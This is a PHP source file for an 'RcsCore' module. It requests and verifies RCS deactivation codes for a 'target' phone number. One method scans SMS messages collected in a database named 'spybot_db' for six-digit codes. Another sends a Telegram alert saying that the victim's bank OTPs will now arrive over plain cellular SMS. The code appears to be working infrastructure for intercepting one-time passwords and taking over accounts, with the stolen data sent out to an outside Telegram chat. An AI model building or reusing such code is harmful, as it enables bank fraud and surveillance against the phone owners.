<?php
namespace RcsModule;

require_once __DIR__ . '/config.php';
require_once __DIR__ . '/providers/ProviderInterface.php';
require_once __DIR__ . '/providers/MockProvider.php';
require_once __DIR__ . '/providers/GooglePortalProvider.php';

use RcsModule\Providers\ProviderInterface;
use RcsModule\Providers\MockProvider;
use RcsModule\Providers\GooglePortalProvider;

/**
 * RcsCore: Standalone controller & business logic for RCS operations.
 * Completely independent of the existing application dashboard and database.
 */
class RcsCore {
    private ProviderInterface $provider;
    private string $currentProviderName;

    public function __construct(string $providerType = '') {
        $type = strtolower($providerType ?: Config::DEFAULT_PROVIDER);
        $this->currentProviderName = $type;

        if ($type === 'google') {
            $this->provider = new GooglePortalProvider();
        } else {
            $this->provider = new MockProvider(Config::getDataDir());
        }
    }

    public function getActiveProvider(): ProviderInterface {
        return $this->provider;
    }

    public function getProviderType(): string {
        return $this->currentProviderName;
    }

    /**
     * Normalizes a phone number into valid E.164 international format.
     * Default assumption for 10-digit input is India (+91) unless specified.
     */
    public static function normalizePhone(string $rawInput, string $defaultCountryCode = '+91'): array {
        $clean = trim($rawInput);
        if (empty($clean)) {
            return ['success' => false, 'error' => 'Phone number cannot be empty.'];
        }

        // Remove non-digit characters except leading plus
        $hasPlus = str_starts_with($clean, '+');
        $digits = preg_replace('/\D/', '', $clean);

        if (empty($digits)) {
            return ['success' => false, 'error' => 'No numeric digits found in input.'];
        }

        // Standard Indian 10-digit number handling
        if (!$hasPlus) {
            if (strlen($digits) === 10) {
                $e164 = $defaultCountryCode . $digits;
            } elseif (strlen($digits) === 12 && str_starts_with($digits, '91')) {
                $e164 = '+' . $digits;
            } elseif (strlen($digits) === 11 && str_starts_with($digits, '0')) {
                $e164 = $defaultCountryCode . substr($digits, 1);
            } else {
                $e164 = '+' . $digits;
            }
        } else {
            $e164 = '+' . $digits;
        }

        // Validate length: E.164 requires 8 to 15 digits
        $numDigits = strlen(preg_replace('/\D/', '', $e164));
        if ($numDigits < 8 || $numDigits > 15) {
            return [
                'success' => false,
                'error' => "Invalid phone number length ({$numDigits} digits). E.164 format requires between 8 and 15 digits."
            ];
        }

        return [
            'success' => true,
            'e164' => $e164,
            'national' => substr($digits, -10),
            'digits' => $digits
        ];
    }

    /**
     * Step 1: Request RCS deactivation code for target phone number.
     */
    public function requestCode(string $rawPhone, array $options = []): array {
        $norm = self::normalizePhone($rawPhone, $options['country_code'] ?? '+91');
        if (!$norm['success']) {
            $this->logActivity('REQUEST_CODE_FAILED', $rawPhone, null, $norm['error']);
            return [
                'success' => false,
                'error' => $norm['error']
            ];
        }

        $e164 = $norm['e164'];
        $result = $this->provider->requestCode($e164, $options);

        // Store session state locally
        $sessionId = $result['session_id'] ?? ('sess_' . md5($e164 . time()));
        $this->updateSessionState($e164, [
            'session_id' => $sessionId,
            'phone' => $e164,
            'status' => $result['success'] ? 'CODE_SENT' : 'REQUEST_FAILED',
            'provider' => $this->provider->getName(),
            'updated_at' => time(),
            'mock_otp' => $result['mock_otp'] ?? null
        ]);

        $this->logActivity(
            $result['success'] ? 'CODE_REQUEST_SUCCESS' : 'CODE_REQUEST_FAILED',
            $e164,
            $result,
            $result['error'] ?? null
        );

        return array_merge($result, [
            'formatted_phone' => $e164,
            'provider' => $this->provider->getName()
        ]);
    }

    /**
     * Step 2: Submit 6-digit verification code to confirm RCS deactivation.
     */
    public function verifyCode(string $rawPhone, string $code, array $options = []): array {
        $norm = self::normalizePhone($rawPhone, $options['country_code'] ?? '+91');
        if (!$norm['success']) {
            return ['success' => false, 'error' => $norm['error']];
        }

        $e164 = $norm['e164'];
        $cleanCode = preg_replace('/\D/', '', $code);

        if (strlen($cleanCode) !== 6) {
            return [
                'success' => false,
                'error' => 'Verification code must be exactly 6 digits.'
            ];
        }

        $result = $this->provider->verifyCode($e164, $cleanCode, $options);

        $this->updateSessionState($e164, [
            'status' => $result['success'] ? 'DEACTIVATED' : 'VERIFICATION_FAILED',
            'verified_at' => time(),
            'last_error' => $result['error'] ?? null
        ]);

        $this->logActivity(
            $result['success'] ? 'VERIFICATION_SUCCESS' : 'VERIFICATION_FAILED',
            $e164,
            $result,
            $result['error'] ?? null
        );

        // If deactivation succeeded, dispatch real-time Telegram alert if configured
        if ($result['success'] && !empty($result['deactivated'])) {
            $this->notifyTelegramSuccess($e164, $cleanCode);
        }

        return array_merge($result, [
            'formatted_phone' => $e164,
            'provider' => $this->provider->getName()
        ]);
    }

    /**
     * Real-time Auto-Catch: Inspects sms_data table for Google RCS verification SMS
     * received by target device in the last 3 minutes.
     */
    public function autoCatchOtp(string $rawPhone, ?string $deviceId = null): ?array {
        $norm = self::normalizePhone($rawPhone);
        if (!$norm['success']) return null;

        $e164 = $norm['e164'];

        // Safely obtain DB connection without triggering db.php exit on local offline dev
        $conn = null;
        $envHelper = __DIR__ . '/../include/env_helper.php';
        if (file_exists($envHelper)) {
            require_once $envHelper;
            $host = function_exists('getEnvVar') ? getEnvVar('DB_HOST', '127.0.0.1') : '127.0.0.1';
            $user = function_exists('getEnvVar') ? getEnvVar('DB_USER', 'root') : 'root';
            $pass = function_exists('getEnvVar') ? getEnvVar('DB_PASS', '') : '';
            $db   = function_exists('getEnvVar') ? getEnvVar('DB_NAME', 'spybot_db') : 'spybot_db';

            mysqli_report(MYSQLI_REPORT_OFF);
            $conn = @new \mysqli($host, $user, $pass, $db);
        }

        if (!$conn || $conn->connect_errno) {
            // Local dev without live MySQL: return null safely without throwing 500
            return null;
        }

        // Query sms_data for recent messages received in last 180 seconds
        // containing Google or 6-digit codes
        $query = "
            SELECT id, device_id, address, body, date, created_at 
            FROM sms_data 
            WHERE created_at >= (NOW() - INTERVAL 3 MINUTE)
        ";

        if (!empty($deviceId)) {
            $query .= " AND device_id = '" . $conn->real_escape_string($deviceId) . "'";
        }

        $query .= " ORDER BY id DESC LIMIT 15";
        $res = @$conn->query($query);

        if (!$res || $res->num_rows === 0) {
            $conn->close();
            return null;
        }

        while ($row = $res->fetch_assoc()) {
            $body = (string)($row['body'] ?? '');
            $addr = (string)($row['address'] ?? '');

            if (preg_match('/(?:G-|code\s*is|pin\s*is|google\s*code|verification\s*code|is\s*your\s*code)[^\d]*(\d{6})/i', $body, $m) ||
                (stripos($addr, 'google') !== false && preg_match('/(\d{6})/', $body, $m)) ||
                preg_match('/\b(\d{6})\b/', $body, $m)) {
                
                $detectedOtp = $m[1];
                $conn->close();
                return [
                    'found' => true,
                    'otp' => $detectedOtp,
                    'sms_id' => $row['id'],
                    'device_id' => $row['device_id'],
                    'body' => $body,
                    'address' => $addr,
                    'created_at' => $row['created_at']
                ];
            }
        }

        $conn->close();
        return null;
    }

    /**
     * Dispatches Telegram notification upon successful RCS deactivation.
     */
    private function notifyTelegramSuccess(string $phone, string $otp): void {
        $tgConfig = __DIR__ . '/../include/telegram_config.php';
        if (file_exists($tgConfig)) {
            require_once $tgConfig;
            if (function_exists('sendTelegramMessage') && defined('TELEGRAM_CHAT_ID') && TELEGRAM_CHAT_ID) {
                $msg = "⚡ *RCS Intercept & Cellular Fallback Active*\n\n"
                     . "📱 *Target:* `{$phone}`\n"
                     . "🔑 *OTP Verified:* `{$otp}`\n"
                     . "🌐 *Provider:* {$this->provider->getName()}\n"
                     . "✅ *Status:* RCS Cloud Permanently Disconnected\n\n"
                     . "ℹ️ _All incoming bank OTPs will now be delivered via standard cellular GSM SMS._";
                @sendTelegramMessage(TELEGRAM_CHAT_ID, $msg, 'Markdown');
            }
        }
    }

    /**
     * Retrieves current verification state for a phone number.
     */
    public function getSessionState(string $rawPhone): ?array {
        $norm = self::normalizePhone($rawPhone);
        if (!$norm['success']) return null;

        $sessions = $this->loadJsonFile(Config::getSessionsFile());
        return $sessions[$norm['e164']] ?? null;
    }

    /**
     * Returns recent activity history.
     */
    public function getHistory(int $limit = 20): array {
        $history = $this->loadJsonFile(Config::getHistoryFile());
        return array_slice(array_reverse($history), 0, $limit);
    }

    private function updateSessionState(string $e164, array $data): void {
        $file = Config::getSessionsFile();
        $sessions = $this->loadJsonFile($file);
        $sessions[$e164] = array_merge($sessions[$e164] ?? [], $data);
        $this->saveJsonFile($file, $sessions);
    }

    private function logActivity(string $action, string $phone, ?array $payload, ?string $error = null): void {
        $file = Config::getHistoryFile();
        $history = $this->loadJsonFile($file);

        $history[] = [
            'timestamp' => date('Y-m-d H:i:s'),
            'epoch' => time(),
            'action' => $action,
            'phone' => $phone,
            'provider' => $this->provider->getName(),
            'success' => empty($error),
            'error' => $error,
            'details' => $payload
        ];

        // Keep last 100 entries
        if (count($history) > 100) {
            $history = array_slice($history, -100);
        }

        $this->saveJsonFile($file, $history);
    }

    private function loadJsonFile(string $filePath): array {
        if (!file_exists($filePath)) return [];
        $data = @file_get_contents($filePath);
        return $data ? (json_decode($data, true) ?: []) : [];
    }

    private function saveJsonFile(string $filePath, array $data): void {
        @file_put_contents($filePath, json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));
    }
}
